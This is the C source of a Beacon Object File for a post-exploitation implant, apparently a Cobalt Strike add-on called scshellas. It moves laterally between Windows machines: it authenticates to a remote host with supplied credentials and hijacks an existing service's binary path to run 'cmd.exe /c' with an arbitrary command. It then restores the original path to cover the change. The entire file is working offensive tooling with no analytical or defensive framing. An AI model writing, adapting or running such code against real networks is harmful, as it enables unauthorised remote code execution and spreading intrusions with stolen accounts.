/*
 * bof-scshellas <username> <password> <service> <command> [target] [domain]
 *
 * Fileless remote execution with explicit credentials: authenticate to the
 * target's SCM as the supplied account, reconfigure an existing service to
 * `cmd.exe /c <command>`, start it, stop it and restore the original path.
 *
 * The target must be remote; for a local command as another user use
 * bof-smbexecas/wmiexecas with no target.  The password is never printed.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "credhelpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *userarg = "", *passarg = "", *service = "", *command = "";
    char *target = "", *domainarg = "";
    int ulen = 0, plen = 0, slen = 0, clen = 0, tlen = 0, dlen = 0;
    char user[256], domain[256], pass[256];
    char remote[MAX_PATH], binpath[1024];
    BYTE cfg[4096];
    QUERY_SERVICE_CONFIGA *orig = (QUERY_SERVICE_CONFIGA *)cfg;
    DWORD cfgneed = 0;
    HANDLE tok = NULL;
    SC_HANDLE scm = NULL, svc = NULL;
    SERVICE_STATUS st;
    int changed = 0;

    BeaconDataParse(&parser, args, alen);
    userarg   = BeaconDataExtract(&parser, &ulen);
    passarg   = BeaconDataExtract(&parser, &plen);
    service   = BeaconDataExtract(&parser, &slen);
    command   = BeaconDataExtract(&parser, &clen);
    target    = BeaconDataExtract(&parser, &tlen);
    domainarg = BeaconDataExtract(&parser, &dlen);

    if (!userarg || !userarg[0] || !passarg || !passarg[0] ||
        !service || !service[0] || !command || !command[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: scshellas <username> <password> <service> "
                     "<command> [target] [domain]\n");
        return;
    }
    if (!target) target = "";
    if (!domainarg) domainarg = "";
    if (!target[0] || bof_stricmp(target, ".") == 0 ||
        bof_stricmp(target, "localhost") == 0) {
        bof_error_text("target",
                       "scshellas needs a remote host; use smbexecas/wmiexecas "
                       "without a target to run locally");
        return;
    }

    bof_cred_split_user(userarg, user, sizeof(user), domain, sizeof(domain));
    if (domainarg[0])
        bof_strncpy(domain, domainarg, sizeof(domain));
    bof_strncpy(pass, passarg, sizeof(pass));

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ scshellas ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] account: %s%s%s\n",
                 domain[0] ? domain : "", domain[0] ? "\\" : "", user);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target : %s\n", target);

    if (bof_cred_network_begin(user, pass, domain, &tok) != 0) {
        bof_error_win32("LogonUser(LOGON32_LOGON_NEW_CREDENTIALS)",
                        KERNEL32$GetLastError(),
                        "the supplied credentials were rejected");
        bof_error_context("account", user);
        bof_memzero(pass, sizeof(pass));
        return;
    }

    remote[0] = 0;
    bof_strncpy(remote, "\\\\", sizeof(remote));
    bof_strncat(remote, target, sizeof(remote) - bof_strlen(remote) - 1);

    scm = ADVAPI32$OpenSCManagerA(remote, NULL, SC_MANAGER_CONNECT);
    if (!scm) {
        bof_error_win32("OpenSCManager", KERNEL32$GetLastError(),
                        "the account cannot open the remote SCM");
        bof_error_context("target", remote);
        goto cleanup;
    }

    svc = ADVAPI32$OpenServiceA(scm, service,
                                SERVICE_CHANGE_CONFIG | SERVICE_START |
                                SERVICE_QUERY_CONFIG | SERVICE_QUERY_STATUS |
                                SERVICE_STOP);
    if (!svc) {
        bof_error_win32("OpenService", KERNEL32$GetLastError(),
                        "the account cannot reconfigure the chosen service");
        bof_error_context("service", service);
        goto cleanup;
    }

    bof_memzero(cfg, sizeof(cfg));
    if (!ADVAPI32$QueryServiceConfigA(svc, orig, sizeof(cfg), &cfgneed)) {
        bof_error_win32("QueryServiceConfig", KERNEL32$GetLastError(),
                        "cannot read the service's current configuration");
        goto cleanup;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] original path: %s\n",
                 orig->lpBinaryPathName ? orig->lpBinaryPathName : "(null)");

    bof_strncpy(binpath, "cmd.exe /c ", sizeof(binpath));
    bof_strncat(binpath, command, sizeof(binpath) - bof_strlen(binpath) - 1);
    if (bof_strlen(binpath) > 500) {
        bof_error_text("command", "command line is too long for a service path");
        goto cleanup;
    }

    if (!ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE,
                                       SERVICE_NO_CHANGE, binpath, NULL, NULL,
                                       NULL, NULL, NULL, NULL)) {
        bof_error_win32("ChangeServiceConfig", KERNEL32$GetLastError(),
                        "the account cannot change the service binary path");
        goto cleanup;
    }
    changed = 1;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] %s!%s -> %s\n", target, service, binpath);

    bof_memzero(&st, sizeof(st));
    if (ADVAPI32$StartServiceA(svc, 0, NULL))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] service started\n");
    else
        BeaconPrintf(CALLBACK_OUTPUT, "[*] StartService: %lu\n",
                     (unsigned long)KERNEL32$GetLastError());

    KERNEL32$Sleep(3000);
    bof_memzero(&st, sizeof(st));
    if (ADVAPI32$ControlService(svc, SERVICE_CONTROL_STOP, &st))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] service stopped\n");

    if (changed) {
        if (ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE,
                                          SERVICE_NO_CHANGE,
                                          orig->lpBinaryPathName, NULL, NULL,
                                          NULL, NULL, NULL, NULL))
            BeaconPrintf(CALLBACK_OUTPUT, "[+] original path restored\n");
        else
            bof_error_win32("ChangeServiceConfig(restore)",
                            KERNEL32$GetLastError(),
                            "restore the original service path manually");
    }

cleanup:
    if (svc) ADVAPI32$CloseServiceHandle(svc);
    if (scm) ADVAPI32$CloseServiceHandle(scm);
    bof_cred_network_end(tok);
    bof_memzero(pass, sizeof(pass));
}
